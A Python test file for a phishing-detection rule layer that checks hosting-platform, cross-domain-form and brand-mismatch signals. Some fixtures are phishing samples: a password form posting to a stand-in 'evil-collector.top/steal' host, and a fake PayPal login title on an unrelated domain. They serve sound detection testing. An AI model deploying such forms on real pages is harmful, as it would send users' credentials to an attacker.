"""规则层测试：平台托管、跨域表单、品牌词不匹配。"""

from bs4 import BeautifulSoup

from risk_rules import page_signals, registrable_domain, rule_check


def test_registrable_domain_handles_multi_suffix():
    assert registrable_domain("a.b.example.com") == "example.com"
    assert registrable_domain("mail.sdu.edu.cn") == "sdu.edu.cn"


def test_platform_and_password_rule():
    soup = BeautifulSoup(
        '<html><body><form><input type="password" name="p"></form></body></html>',
        "html.parser")
    sig = page_signals(soup, "https://abc.vercel.app/login")
    assert sig["platform_hosted"] == 1 and sig["has_password"] == 1
    hit, reasons = rule_check(sig)
    assert hit and any("免费托管平台" in r for r in reasons)


def test_cross_domain_form_rule():
    soup = BeautifulSoup(
        '<html><body><form action="https://evil-collector.top/steal">'
        '<input type="password"></form></body></html>', "html.parser")
    sig = page_signals(soup, "https://mybank.example.com/login")
    assert sig["cross_domain_form"] == 1
    hit, reasons = rule_check(sig)
    assert hit


def test_brand_mismatch_rule():
    soup = BeautifulSoup(
        '<html><head><title>PayPal 登录</title></head>'
        '<body><form><input type="password"></form></body></html>', "html.parser")
    sig = page_signals(soup, "https://secure-login.example.org/")
    assert sig["brand_mismatch"] == 1
    hit, reasons = rule_check(sig)
    assert hit


def test_clean_page_no_rule():
    soup = BeautifulSoup('<html><head><title>Example</title></head><body><p>hello</p></body></html>',
                         "html.parser")
    sig = page_signals(soup, "https://example.com/")
    hit, reasons = rule_check(sig)
    assert not hit and reasons == []
